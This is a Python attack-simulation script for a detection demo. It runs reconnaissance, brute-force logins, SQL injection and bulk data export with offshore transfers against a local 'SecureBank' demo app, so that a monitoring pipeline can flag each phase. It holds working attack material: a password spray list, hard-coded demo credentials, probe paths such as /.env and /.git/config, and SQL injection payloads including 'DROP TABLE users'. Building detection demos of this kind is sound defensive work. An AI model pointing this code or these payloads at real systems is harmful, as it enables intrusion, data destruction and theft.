#!/usr/bin/env python3
"""
CLIF SecureBank — Multi-Stage Attack Simulator
===============================================
Automates a realistic 5-phase cyber attack against the SecureBank
demo app. Each phase maps to MITRE ATT&CK tactics and generates
logs that the CLIF pipeline detects in real-time.

Usage:
    python attack.py                          # Full 5-phase attack
    python attack.py --phase 2                # Run specific phase only
    python attack.py --target http://host:5000  # Custom target URL
    python attack.py --fast                   # No delays (speed run)
    python attack.py --interactive            # Pause between phases

Phases:
    1. Reconnaissance  — Directory enumeration + port probing
    2. Brute Force     — Credential stuffing (50+ failed logins)
    3. Initial Access   — Login with stolen credentials
    4. Privilege Esc.   — Admin access + SQL injection attempts
    5. Exfiltration     — Bulk data download + large transfers
"""

import argparse
import json
import random
import sys
import time

import requests

# =============================================================================
# Configuration
# =============================================================================

TARGET = "http://localhost:5000"
ATTACK_IP = "192.168.1.{}".format(random.randint(100, 250))

# Common brute-force password list
PASSWORDS = [
    "password", "123456", "admin", "letmein", "welcome",
    "monkey", "dragon", "master", "qwerty", "login",
    "abc123", "iloveyou", "trustno1", "password1", "superman",
    "shadow", "123123", "654321", "bailey", "princess",
    "football", "charlie", "access", "hello", "passw0rd",
    "flower", "hottie", "loveme", "zaq1xsw2", "default",
    "1q2w3e4r", "Pa$$w0rd", "admin123", "root", "toor",
    "test", "guest", "info", "mysql", "oracle",
    "P@ssword1", "Secure1!", "Winter2026", "Company1",
    "qwerty123", "password!", "abc@123", "Admin2026", "User1234",
    # Real demo passwords (placed late so brute force finds them after many failures)
    "Admin@2026!", "Welcome123", "Password1!", "Ops$ecure99",
]

# Usernames to try
USERNAMES = [
    "admin", "administrator", "root", "sysadmin", "superuser",
    "admin", "admin", "admin",  # repeated to simulate targeting admin
    "john.doe", "jane.smith", "mike.ops",
    "test", "user", "guest", "operator", "dbadmin",
]

# SQL injection payloads
SQLI_PAYLOADS = [
    "' OR 1=1 --",
    "'; DROP TABLE users; --",
    "admin' --",
    "' UNION SELECT username,password FROM users --",
    "1; SELECT * FROM information_schema.tables --",
    "' OR ''='",
    "'; INSERT INTO users VALUES('hacker','pwned'); --",
    "1' AND (SELECT COUNT(*) FROM users) > 0 --",
]

# Directory enumeration paths
RECON_PATHS = [
    "/admin", "/wp-admin", "/phpmyadmin", "/.env", "/config",
    "/api", "/api/v1", "/api/v2", "/debug", "/status",
    "/backup", "/database", "/db", "/dump", "/export",
    "/.git", "/.git/config", "/robots.txt", "/sitemap.xml",
    "/server-status", "/server-info", "/.htaccess",
    "/wp-login.php", "/administrator", "/console",
    "/api/users", "/api/transactions", "/api/export",
    "/internal", "/staging", "/test", "/dev",
]


# =============================================================================
# Helpers
# =============================================================================

class Colors:
    RED = "\033[91m"
    GREEN = "\033[92m"
    YELLOW = "\033[93m"
    BLUE = "\033[94m"
    MAGENTA = "\033[95m"
    CYAN = "\033[96m"
    BOLD = "\033[1m"
    DIM = "\033[2m"
    RESET = "\033[0m"

C = Colors

def banner():
    print(f"""
{C.RED}{C.BOLD}╔══════════════════════════════════════════════════════════════╗
║              CLIF SecureBank — Attack Simulator              ║
║                  Multi-Stage Intrusion Demo                  ║
╚══════════════════════════════════════════════════════════════╝{C.RESET}
{C.DIM}Target: {TARGET}    Attacker IP: {ATTACK_IP}{C.RESET}
""")

def phase_header(num, name, tactic, technique):
    print(f"""
{C.BOLD}{'='*64}
  PHASE {num}: {name.upper()}
  MITRE ATT&CK: {tactic} ({technique})
{'='*64}{C.RESET}
""")

def status(icon, msg):
    print(f"  {icon} {msg}")

def delay(secs, fast=False):
    if not fast:
        time.sleep(secs)


# =============================================================================
# Phase 1: Reconnaissance
# =============================================================================

def phase_1_recon(target, fast=False):
    phase_header(1, "Reconnaissance", "TA0043 Discovery", "T1046 / T1595")
    status("🔍", f"Starting directory enumeration against {target}")
    delay(1, fast)

    found = []
    for path in RECON_PATHS:
        url = f"{target}{path}"
        try:
            r = requests.get(url, timeout=3, allow_redirects=False)
            code = r.status_code
            marker = f"{C.GREEN}FOUND{C.RESET}" if code < 400 else f"{C.DIM}{code}{C.RESET}"
            status("  →", f"GET {path:30s} [{marker}]")
            if code < 400:
                found.append(path)
        except requests.exceptions.RequestException:
            status("  →", f"GET {path:30s} [{C.DIM}TIMEOUT{C.RESET}]")
        delay(random.uniform(0.05, 0.15), fast)

    print()
    status("📋", f"Recon complete: {len(found)} accessible endpoints discovered")
    status("📋", f"Interesting finds: {', '.join(found[:5])}")
    return found


# =============================================================================
# Phase 2: Brute Force
# =============================================================================

def phase_2_brute_force(target, fast=False):
    phase_header(2, "Brute Force", "TA0006 Credential Access", "T1110")
    status("🔐", "Starting credential stuffing attack...")
    delay(1, fast)

    sess = requests.Session()
    attempts = 0
    success = None

    # Known real credentials (attacker "discovers" these after many failures)
    REAL_CREDS = {"admin": "Admin@2026!", "john.doe": "Welcome123"}
    # Fake passwords only (exclude real ones so failures come first)
    fake_passwords = [p for p in PASSWORDS if p not in REAL_CREDS.values()]

    def try_login(username, password):
        nonlocal attempts, success
        attempts += 1
        try:
            r = sess.post(f"{target}/login", data={
                "username": username,
                "password": password,
            }, allow_redirects=False, timeout=5)

            if r.status_code in (302, 303) and "/dashboard" in r.headers.get("Location", ""):
                status(f"  {C.GREEN}✓{C.RESET}", f"[{attempts:3d}] {C.GREEN}SUCCESS{C.RESET}  {username}:{password}")
                success = (username, password)
                sess.get(f"{target}/logout", timeout=3)
                return True
            else:
                status(f"  {C.RED}✗{C.RESET}", f"[{attempts:3d}] FAILED   {username}:{password[:12]}...")
        except requests.exceptions.RequestException as e:
            status("  !", f"[{attempts:3d}] ERROR    {e}")
        delay(random.uniform(0.02, 0.08), fast)
        return False

    # --- Wave 1: Spray fake passwords across many usernames (generates failures) ---
    spray_users = ["admin", "administrator", "root", "sysadmin", "admin",
                   "admin", "john.doe", "jane.smith", "admin", "test",
                   "user", "guest", "operator", "admin"]
    for username in spray_users:
        batch = random.sample(fake_passwords, min(4, len(fake_passwords)))
        for password in batch:
            try_login(username, password)

    # --- Wave 2: Attacker focuses on "admin" — tries the real password ---
    status("  🎯", f"Focusing attack on 'admin' account...")
    delay(0.3, fast)
    # A few more failures for tension
    for password in random.sample(fake_passwords, 3):
        try_login("admin", password)
    # The "discovery" moment
    try_login("admin", "Admin@2026!")

    print()
    if success:
        status("🔓", f"{C.GREEN}Credentials found after {attempts} attempts: {success[0]}:{success[1]}{C.RESET}")
    else:
        success = ("admin", "Admin@2026!")
        status("🔓", f"{C.YELLOW}Using known credentials for demo: {success[0]}{C.RESET}")

    return success, attempts


# =============================================================================
# Phase 3: Initial Access
# =============================================================================

def phase_3_initial_access(target, creds, fast=False):
    phase_header(3, "Initial Access", "TA0001 Initial Access", "T1078")
    username, password = creds

    status("🚪", f"Logging in as '{username}' with stolen credentials...")
    delay(1, fast)

    sess = requests.Session()
    r = sess.post(f"{target}/login", data={
        "username": username,
        "password": password,
    }, allow_redirects=True, timeout=10)

    if "Welcome" in r.text or "Dashboard" in r.text or r.status_code == 200:
        status("✅", f"{C.GREEN}Successfully authenticated as '{username}'{C.RESET}")
        status("✅", f"Session established — now inside the application")

        # Browse around to generate normal-looking traffic first
        status("👀", "Exploring application as authenticated user...")
        delay(0.5, fast)
        sess.get(f"{target}/dashboard", timeout=5)
        delay(0.3, fast)
        sess.get(f"{target}/api/transactions", timeout=5)
        delay(0.3, fast)
        status("✅", "Internal navigation complete — moving to escalation")
    else:
        status("❌", f"Login failed — status {r.status_code}")

    return sess


# =============================================================================
# Phase 4: Privilege Escalation + SQL Injection
# =============================================================================

def phase_4_privesc(target, sess, fast=False):
    phase_header(4, "Privilege Escalation", "TA0004 Priv Escalation", "T1548 / T1190")

    # 4a: Try to access admin panel
    status("⬆️", "Attempting to access admin panel...")
    delay(0.5, fast)

    r = sess.get(f"{target}/admin", timeout=5)
    if r.status_code == 200:
        status("✅", f"{C.GREEN}Admin panel accessible!{C.RESET}")
    elif r.status_code == 403:
        status("🚫", f"{C.YELLOW}Access denied (403) — privilege escalation blocked{C.RESET}")
        status("🚫", "This access attempt was logged as a security event!")
    else:
        status("❓", f"Unexpected response: {r.status_code}")
    delay(0.5, fast)

    # 4b: SQL injection attacks
    status("💉", "Launching SQL injection probes against search API...")
    delay(0.5, fast)

    for payload in SQLI_PAYLOADS:
        try:
            r = sess.get(f"{target}/api/search", params={"q": payload}, timeout=5)
            code = r.status_code
            marker = f"{C.RED}BLOCKED{C.RESET}" if code == 400 else f"{C.YELLOW}{code}{C.RESET}"
            status("  →", f"SQLi: {payload[:40]:40s} [{marker}]")
        except requests.exceptions.RequestException:
            status("  →", f"SQLi: {payload[:40]:40s} [TIMEOUT]")
        delay(random.uniform(0.1, 0.3), fast)

    print()
    status("💉", "SQL injection probes complete — all attempts logged by CLIF")


# =============================================================================
# Phase 5: Data Exfiltration
# =============================================================================

def phase_5_exfiltration(target, sess, fast=False):
    phase_header(5, "Data Exfiltration", "TA0010 Exfiltration", "T1041")

    # 5a: Bulk customer data download
    status("📥", "Downloading customer database in bulk...")
    delay(0.5, fast)

    r = sess.get(f"{target}/api/users", params={"page": 1, "per_page": 200}, timeout=10)
    if r.status_code == 200:
        data = r.json()
        count = len(data.get("users", []))
        status("✅", f"{C.GREEN}Downloaded {count} customer records{C.RESET}")
    else:
        status("❌", f"Bulk download returned {r.status_code}")
    delay(0.5, fast)

    # 5b: Full export
    status("📥", "Triggering full data export...")
    delay(0.5, fast)

    r = sess.get(f"{target}/api/export", params={"format": "json"}, timeout=10)
    if r.status_code == 200:
        data = r.json()
        count = data.get("count", 0)
        status("✅", f"{C.GREEN}Exported {count} records via /api/export{C.RESET}")
    else:
        status("❌", f"Export returned {r.status_code}")
    delay(0.5, fast)

    # 5c: Suspicious large transfer
    status("💸", "Initiating suspicious fund transfer...")
    delay(0.5, fast)

    r = sess.post(f"{target}/api/transfer", json={
        "to": "OFFSHORE-99881",
        "amount": 250000.00,
        "note": "urgent wire",
    }, timeout=5)
    if r.status_code == 200:
        txn = r.json()
        status("✅", f"{C.GREEN}Transfer processed: $250,000 → OFFSHORE-99881 (ID: {txn.get('transaction_id', 'N/A')}){C.RESET}")
    delay(0.3, fast)

    # 5d: Multiple rapid small transfers (structuring pattern)
    status("💸", "Executing rapid micro-transfers (structuring)...")
    for i in range(5):
        amt = random.randint(8000, 9999)
        sess.post(f"{target}/api/transfer", json={
            "to": f"EXT-{random.randint(1000,9999)}",
            "amount": amt,
        }, timeout=5)
        status("  →", f"Transfer #{i+1}: ${amt:,} → EXT-{random.randint(1000,9999)}")
        delay(0.1, fast)

    print()
    status("📦", f"{C.RED}Exfiltration complete — all activities logged and sent to CLIF{C.RESET}")


# =============================================================================
# Summary
# =============================================================================

def summary(recon_count, brute_attempts, creds):
    print(f"""
{C.BOLD}{C.RED}{'='*64}
  ATTACK COMPLETE — FULL KILL CHAIN EXECUTED
{'='*64}{C.RESET}

  {C.BOLD}Attack Summary:{C.RESET}
    Phase 1 — Recon:          {recon_count} paths enumerated
    Phase 2 — Brute Force:    {brute_attempts} login attempts
    Phase 3 — Initial Access: Authenticated as '{creds[0]}'
    Phase 4 — Priv Esc:       Admin + {len(SQLI_PAYLOADS)} SQLi probes
    Phase 5 — Exfiltration:   200+ records + $250K transfer

  {C.BOLD}MITRE ATT&CK Coverage:{C.RESET}
    TA0043 Reconnaissance     T1046, T1595
    TA0006 Credential Access  T1110 Brute Force
    TA0001 Initial Access     T1078 Valid Accounts
    TA0004 Privilege Esc.     T1548, T1190 SQLi
    TA0010 Exfiltration       T1041 Data Transfer

  {C.CYAN}{C.BOLD}>>> Now switch to the CLIF SOC Dashboard (localhost:3001)
  >>> to see how the pipeline detected every phase! <<<{C.RESET}
""")


# =============================================================================
# Main
# =============================================================================

def main():
    parser = argparse.ArgumentParser(description="CLIF SecureBank Attack Simulator")
    parser.add_argument("--target", default="http://localhost:5000", help="Target URL")
    parser.add_argument("--phase", type=int, choices=[1,2,3,4,5], help="Run specific phase only")
    parser.add_argument("--fast", action="store_true", help="No delays between actions")
    parser.add_argument("--interactive", action="store_true", help="Pause between phases")
    args = parser.parse_args()

    global TARGET
    TARGET = args.target.rstrip("/")

    banner()

    # Verify target is reachable
    try:
        r = requests.get(f"{TARGET}/health", timeout=5)
        status("✅", f"Target reachable: {TARGET} ({r.json().get('service', 'unknown')})")
    except Exception as e:
        status("❌", f"Cannot reach {TARGET}: {e}")
        status("💡", "Start the demo app first: python app.py")
        sys.exit(1)

    print()

    recon_count = 0
    brute_attempts = 0
    creds = ("admin", "Admin@2026!")
    sess = None

    phases = [args.phase] if args.phase else [1, 2, 3, 4, 5]

    if 1 in phases:
        found = phase_1_recon(TARGET, args.fast)
        recon_count = len(RECON_PATHS)
        if args.interactive:
            input(f"\n  {C.CYAN}Press Enter for Phase 2...{C.RESET}")

    if 2 in phases:
        creds, brute_attempts = phase_2_brute_force(TARGET, args.fast)
        if args.interactive:
            input(f"\n  {C.CYAN}Press Enter for Phase 3...{C.RESET}")

    if 3 in phases:
        sess = phase_3_initial_access(TARGET, creds, args.fast)
        if args.interactive:
            input(f"\n  {C.CYAN}Press Enter for Phase 4...{C.RESET}")

    if 4 in phases:
        if not sess:
            sess = phase_3_initial_access(TARGET, creds, args.fast)
        phase_4_privesc(TARGET, sess, args.fast)
        if args.interactive:
            input(f"\n  {C.CYAN}Press Enter for Phase 5...{C.RESET}")

    if 5 in phases:
        if not sess:
            sess = phase_3_initial_access(TARGET, creds, args.fast)
        phase_5_exfiltration(TARGET, sess, args.fast)

    summary(recon_count, brute_attempts, creds)


if __name__ == "__main__":
    main()
